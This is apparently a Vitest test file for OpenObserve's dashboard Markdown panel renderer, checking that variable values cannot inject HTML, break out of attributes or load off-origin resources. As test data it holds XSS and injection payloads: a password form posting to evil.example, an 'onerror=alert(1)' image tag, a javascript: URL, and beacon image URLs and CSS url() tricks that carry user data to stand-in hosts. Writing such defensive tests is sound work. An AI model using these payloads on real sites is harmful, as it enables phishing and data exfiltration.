// Copyright 2026 OpenObserve Inc.
//
// This program is free software: you can redistribute it and/or modify
// it under the terms of the GNU Affero General Public License as published by
// the Free Software Foundation, either version 3 of the License, or
// (at your option) any later version.
//
// This program is distributed in the hope that it will be useful
// but WITHOUT ANY WARRANTY; without even the implied warranty of
// MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
// GNU Affero General Public License for more details.
//
// You should have received a copy of the GNU Affero General Public License
// along with this program.  If not, see <http://www.gnu.org/licenses/>.

import { describe, expect, it } from "vitest";
import indexHtml from "../../../index.html?raw";
import { marked } from "marked";
import { renderMarkdownPanel } from "@/utils/dashboard/markdownPanel";
import { sanitizeMarkdownPanel } from "@/utils/dashboard/markdownPanelSanitizer";

const FORM_PAYLOAD =
  '<form action="https://evil.example/x"><input type="password" name="p"><button>Login</button></form>';

const mount = (fragment: DocumentFragment): HTMLDivElement => {
  const inert = document.implementation.createHTMLDocument("");
  const container = inert.createElement("div");
  container.append(inert.importNode(fragment, true));
  return container;
};

const render = (content: string, value: unknown) =>
  mount(renderMarkdownPanel(content, { values: [{ name: "x", type: "textbox", value }] }));

describe("renderMarkdownPanel", () => {
  it("renders a URL-supplied form payload as text, not as a form", () => {
    const out = render("Hello ${x}", FORM_PAYLOAD);

    expect(out.querySelector("form")).toBeNull();
    expect(out.querySelector("input")).toBeNull();
    expect(out.textContent).toContain(FORM_PAYLOAD);
  });

  it("renders Markdown image and link syntax in a value as literal text", () => {
    const out = render(
      "Hello ${x}",
      "![x](https://evil.example/beacon) [login](https://evil.example)",
    );

    expect(out.querySelector("img")).toBeNull();
    expect(out.querySelector("a")).toBeNull();
    expect(out.textContent).toBe(
      "Hello ![x](https://evil.example/beacon) [login](https://evil.example)\n",
    );
  });

  it("keeps a value inside a raw HTML attribute from breaking out", () => {
    const out = render('<div title="${x}">t</div>', '"><img src=x>');

    expect(out.querySelector("img")).toBeNull();
    expect(out.querySelector("div")?.getAttribute("title")).toBe('"><img src=x>');
  });

  it("keeps a value inside an unquoted raw HTML attribute from adding attributes", () => {
    const out = render("<a href=${x}>t</a>", "https://evil.example style=position:fixed;inset:0");
    const link = out.querySelector("a");

    expect(link?.hasAttribute("style")).toBe(false);
    expect(link?.getAttribute("href")).toBe("https://evil.example style=position:fixed;inset:0");
  });

  it("shows values unchanged in text and code spans", () => {
    const out = render("Service `${x}` is ${x}", "api_gw-1.prod & co");

    expect(out.querySelector("code")?.textContent).toBe("api_gw-1.prod & co");
    expect(out.textContent).toBe("Service api_gw-1.prod & co is api_gw-1.prod & co\n");
  });

  it("still renders the panel's own Markdown around variables", () => {
    const out = render("# Region ${x}\n\n[open](https://example.com/?r=${x})", "us-east-1");

    expect(out.querySelector("h1")?.textContent).toBe("Region us-east-1");
    expect(out.querySelector("a")?.getAttribute("href")).toBe("https://example.com/?r=us-east-1");
  });

  it("joins multi-value variables with the requested format", () => {
    const out = render("${x:doublequote}", ["a", "b"]);

    expect(out.textContent).toBe('"a","b"\n');
  });

  it("inserts values verbatim in fenced code, before digits and with replacement patterns", () => {
    const out = render("```\n${x}\n```\n\n${x}5", "$&$1 <i>");

    expect(out.querySelector("pre code")?.textContent).toBe("$&$1 <i>\n");
    expect(out.querySelector("p")?.textContent).toBe("$&$1 <i>5");
    expect(out.querySelector("i")).toBeNull();
  });

  it("strips a javascript: URL supplied as a link target", () => {
    const out = render("[open](${x})", "javascript:alert(1)");

    expect(out.querySelector("a")?.getAttribute("href") ?? null).toBeNull();
  });

  it("opens a cross-origin link in a new tab while its variable value stays escaped", () => {
    const out = render(
      "[docs](https://docs.example.org/?q=${x}) ${x}",
      "<img src=x onerror=alert(1)>'",
    );
    const link = out.querySelector("a");

    expect(out.querySelector("img")).toBeNull();
    expect(link?.getAttribute("href")).toBe(
      "https://docs.example.org/?q=<img src=x onerror=alert(1)>'",
    );
    expect(link?.getAttribute("target")).toBe("_blank");
    expect(link?.getAttribute("rel")).toBe("noopener noreferrer");
    expect(out.textContent).toContain("<img src=x onerror=alert(1)>'");
  });

  it("opens cross-origin raw anchors and areas in a new tab and keeps same-origin ones in place", () => {
    const out = render(
      `<a href="/web/logs">same</a> <map name="m"><area href="https://docs.example.org/a"></map> ` +
        `<a href="https://docs.example.org/b" target="_top">${"${x}"}</a>`,
      "v",
    );
    const [same, cross] = Array.from(out.querySelectorAll("a"));

    expect(same.hasAttribute("target")).toBe(false);
    expect(cross.getAttribute("target")).toBe("_blank");
    expect(cross.textContent).toBe("v");
    expect(out.querySelector("area")?.getAttribute("target")).toBe("_blank");
  });

  it("loads nothing off-origin from an author style block, HTML or SVG, without variables", () => {
    const md =
      '<style>.q:is(:root:has([data-test-selected-value^="a"]) *){background:url(https://other.example/q)}' +
      "@font-face{font-family:Geist;src:url(https://other.example/f.woff);unicode-range:U+61}</style>\n\n" +
      '<svg><style>.s{fill:url("https://other.example/s#f")}</style></svg>\n\n# Hi';
    const container = mount(renderMarkdownPanel(md, { values: [] }));

    expect(container.querySelector("style")).toBeNull();
    expect(container.innerHTML).not.toContain("other.example");
  });

  it("drops style elements wherever they appear", () => {
    for (const md of [
      "<style>body{display:none}</style>\n\n# Hi",
      "# Hi\n\nsome text\n\n<style>body{display:none}</style>",
      "hello <style>body{display:none}</style>",
    ]) {
      const container = mount(renderMarkdownPanel(md, {}));

      expect(container.querySelector("style")).toBeNull();
    }
  });
});

describe("renderMarkdownPanel resource guard", () => {
  const renderWith = (content: string, values: unknown[]) =>
    mount(renderMarkdownPanel(content, { values }));

  const QUERY_VAR = { name: "e", type: "query_values", value: "alice@corp.example" };

  it("drops an off-origin image filled from a query_values variable", () => {
    const out = renderWith("![x](https://x.example/?v=${e:percentencode})", [QUERY_VAR]);

    expect(out.querySelector("img")?.hasAttribute("src")).toBe(false);
  });

  it("drops the value in a path, with entities, and across several variables", () => {
    const out = renderWith(
      '![p](https://x.example/${e}/p.png) <img id="m" src="https://${h}.x.example/?v=${e}"> <img id="q" src="https://x.example/?v=${q}">',
      [
        QUERY_VAR,
        { name: "h", type: "query_values", value: "db-1" },
        { name: "q", type: "query_values", value: 'a"b&c' },
      ],
    );

    for (const img of Array.from(out.querySelectorAll("img"))) {
      expect(img.hasAttribute("src")).toBe(false);
    }
    expect(out.querySelectorAll("img")).toHaveLength(3);
  });

  it("drops data-derived srcset and style url() in raw HTML", () => {
    const out = renderWith(
      '<img srcset="https://x.example/?v=${e} 1x"> <span style="background:url(https://x.example/?v=${e})">t</span>',
      [QUERY_VAR],
    );

    expect(out.querySelector("img")?.hasAttribute("srcset")).toBe(false);
    expect(out.querySelector("span")?.getAttribute("style")).toBe("background:url()");
  });

  it("renders a frameset document as an empty fragment", () => {
    const out = renderWith('<frameset><frame src="https://x.example/?v=${e}"></frameset>', [
      QUERY_VAR,
    ]);

    expect(out.innerHTML).toBe("");
  });

  it("drops data-derived url() in an SVG filter attribute", () => {
    const out = renderWith('<svg><rect filter="url(https://x.example/?v=${e}#f)"></rect></svg>', [
      QUERY_VAR,
    ]);

    expect(out.querySelector("rect")?.getAttribute("filter")).toBe("url()");
  });

  it("drops static and custom-variable off-origin images, keeping same-origin ones and links", () => {
    const out = renderWith(
      "![s](https://cdn.example/logo.png) ![c](https://cdn.example/${c}.png) ![o](/web/x?v=${e}) [l](https://x.example/?v=${e})",
      [QUERY_VAR, { name: "c", type: "custom", value: "brand" }],
    );
    const [s, c, o] = Array.from(out.querySelectorAll("img"));

    expect(s.hasAttribute("src")).toBe(false);
    expect(c.hasAttribute("src")).toBe(false);
    expect(o.getAttribute("src")).toBe("/web/x?v=alice@corp.example");
    expect(out.querySelector("a")?.getAttribute("href")).toBe(
      "https://x.example/?v=alice@corp.example",
    );
  });
  it("does not let a URL in a non-loading position allow the same filled image", () => {
    const out = renderWith(
      '<input src="https://evil.example/?g=alice%40corp.example">\n\n![](https://evil.example/?g=${e:percentencode})',
      [QUERY_VAR],
    );

    expect(out.querySelector("img")?.hasAttribute("src")).toBe(false);
  });

  it("keeps variable-host navigation when the app disables DNS prefetch", () => {
    const page = new DOMParser().parseFromString(indexHtml, "text/html");
    const meta = page.head.querySelector(
      'meta[http-equiv="x-dns-prefetch-control"][content="off"]',
    );
    expect(meta).not.toBeNull();
    document.head.append(meta!);
    try {
      const out = renderWith("[go](https://${cluster}.example.com/x)", [
        { name: "cluster", type: "query_values", value: "west" },
      ]);
      const link = out.querySelector("a");
      expect(link?.getAttribute("href")).toBe("https://west.example.com/x");
      expect(link?.getAttribute("rel")).toBe("noopener noreferrer");
    } finally {
      meta!.remove();
    }
  });

  it("drops a link whose host carries a value and keeps one whose query does", () => {
    const out = renderWith(
      "[h](https://${h}.other.example/) [q](https://other.example/t?id=${e:percentencode})",
      [QUERY_VAR, { name: "h", type: "query_values", value: "db-1" }],
    );
    const [h, q] = Array.from(out.querySelectorAll("a"));

    expect(h.hasAttribute("href")).toBe(false);
    expect(q.getAttribute("href")).toBe("https://other.example/t?id=alice%40corp.example");
  });

  it("drops a static off-origin image next to a multi-select value shown as text", () => {
    const out = renderWith("Hosts: ${m}\n\n![s](https://cdn.example/logo.png)", [
      { name: "m", type: "query_values", value: ["a b", "c/d"] },
    ]);

    expect(out.textContent).toContain("Hosts: a b,c/d");
    expect(out.querySelector("img")?.hasAttribute("src")).toBe(false);
  });

  it("guards a panel whose data value is empty", () => {
    const out = renderWith("${e}![s](https://cdn.example/logo.png)", [
      { name: "e", type: "query_values", value: "" },
    ]);

    expect(out.querySelector("img")?.hasAttribute("src")).toBe(false);
  });

  it("renders Markdown with only non-data variables exactly as the sanitizer does, compared in an inert document", () => {
    const md = "# ${c}\n\n![s](https://cdn.example/${c}.png) [l](https://other.example/)";

    expect(
      mount(renderMarkdownPanel(md, { values: [{ name: "c", type: "custom", value: "logo" }] }))
        .innerHTML,
    ).toBe(mount(sanitizeMarkdownPanel(marked(md.replaceAll("${c}", "logo")) as string)).innerHTML);
  });

  it("guards Markdown without data variables when its dashboard shows a query value", () => {
    const md = "![s](https://cdn.example/logo.png) [l](https://other.example/)";
    const out = mount(renderMarkdownPanel(md, { values: [] }, undefined, { guardAll: true }));

    expect(out.querySelector("img")?.hasAttribute("src")).toBe(false);
    expect(out.querySelector("a")?.getAttribute("href")).toBe("https://other.example/");
  });

  it("strips raw-HTML ids and classes that imitate an HTML panel scope", () => {
    const out = mount(
      renderMarkdownPanel('<div id="o2-html-panel-p1" class="o2-html-panel-x k">t</div>', {
        values: [],
      }),
    );

    expect(out.querySelector("div")?.hasAttribute("id")).toBe(false);
    expect(out.querySelector("div")?.getAttribute("class")).toBe("k");
  });

  it("renders Markdown without variables exactly as the sanitizer does, compared in an inert document", () => {
    const md = "# T\n\n![s](https://cdn.example/logo.png) [l](https://other.example/)";

    expect(mount(renderMarkdownPanel(md, { values: [] })).innerHTML).toBe(
      mount(sanitizeMarkdownPanel(marked(md) as string)).innerHTML,
    );
  });
});
